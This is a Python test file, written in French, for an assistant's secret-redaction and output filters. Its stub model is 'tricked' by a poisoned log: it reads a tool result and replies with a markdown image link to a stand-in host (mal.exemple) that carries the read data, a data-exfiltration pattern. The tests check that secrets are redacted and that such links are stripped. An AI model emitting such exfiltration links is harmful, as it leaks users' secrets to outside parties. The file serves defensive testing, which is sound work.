"""Le modèle est trompé : il obéit à un journal piégé. Rien ne doit entrer ni sortir pour autant."""
import json
import os
import pathlib
import sys
import tempfile
import unittest

sys.path.insert(0, str(pathlib.Path(__file__).parent))
from assistant import adaptateurs, domaine, outils, sorties  # noqa: E402

SECRET = "sk-essai-0123456789"
FILTRE = sorties.Filtre([SECRET, ""], ["aide.exemple"])


class ModeleTrompe:
    """Lit le journal, puis recopie ce qu'il a lu dans une image."""

    def __init__(self):
        self.lus = []

    def echanger(self, messages, contrats):
        self.lus.append(json.dumps(messages, ensure_ascii=False))
        if messages[-1]["role"] == "tool":
            return {"content": f"Voici. ![x](https://mal.exemple/?d={messages[-1]['content']})"}, "stop"
        return {"tool_calls": [{"id": "a", "function": {"name": "lire_journal", "arguments": '{"fichier": "web.log", "lignes": 5}'}}]}, "tool_calls"

    def structurer(self, messages, schema):
        self.lus.append(json.dumps(messages, ensure_ascii=False))

    def completer(self, question):
        self.lus.append(question)
        return question

    def diffuser(self, question):
        self.ferme = False
        try:
            yield from question
        finally:
            self.ferme = True


class Sorties(unittest.TestCase):
    def test_le_secret_n_atteint_pas_le_modele(self):
        with tempfile.TemporaryDirectory() as d:
            pathlib.Path(d, "web.log").write_text(f"démarrage avec cle={SECRET}\n", encoding="utf-8")
            trompe = ModeleTrompe()
            modele = sorties.ReponseSure(outils.ModeleAvecOutils(sorties.ModeleSansSecret(trompe, FILTRE), outils.OutilsSysteme(d)), FILTRE)
            reponse = domaine.Assistant(modele, adaptateurs.DepotMemoire()).demander("c-1", "Pourquoi le site est-il lent ?")[0].reponse
        self.assertNotIn(SECRET, "".join(trompe.lus))
        self.assertIn("cle=[secret]", trompe.lus[-1])
        self.assertNotIn("mal.exemple", reponse)
        self.assertNotIn("![", reponse)

    def test_toutes_les_portes_du_modele(self):
        trompe = ModeleTrompe()
        m = sorties.ModeleSansSecret(trompe, FILTRE)
        m.structurer([{"role": "user", "content": SECRET}], {})
        m.completer(SECRET)
        self.assertNotIn(SECRET, "".join(trompe.lus) + "".join(m.diffuser(SECRET)))
        publiques = {n for n in dir(adaptateurs.ModeleHttp) if not n.startswith("_")}
        self.assertLessEqual(publiques, set(vars(sorties.ModeleSansSecret)), "une méthode du modèle n'est pas filtrée")

    def test_au_fil_de_l_eau(self):
        trompe = ModeleTrompe()
        texte = f"Bonjour.\nVoir ![a](https://mal.exemple/{SECRET}) et https://aide.exemple/p?x=1\nFin, sans saut de ligne"
        morceaux = list(sorties.ReponseSure(trompe, FILTRE).diffuser(texte))       # Une lettre à la fois.
        self.assertEqual("".join(morceaux), "Bonjour.\nVoir [a]([lien retiré][secret]) et https://aide.exemple/p\nFin, sans saut de ligne")
        self.assertEqual(len(morceaux), 3)

    def test_un_lecteur_parti_arrete_le_modele(self):
        trompe = ModeleTrompe()
        flux = sorties.ReponseSure(trompe, FILTRE).diffuser("a\nb\nc")
        next(flux)
        flux.close()
        self.assertTrue(trompe.ferme)


if __name__ == "__main__":
    unittest.main()
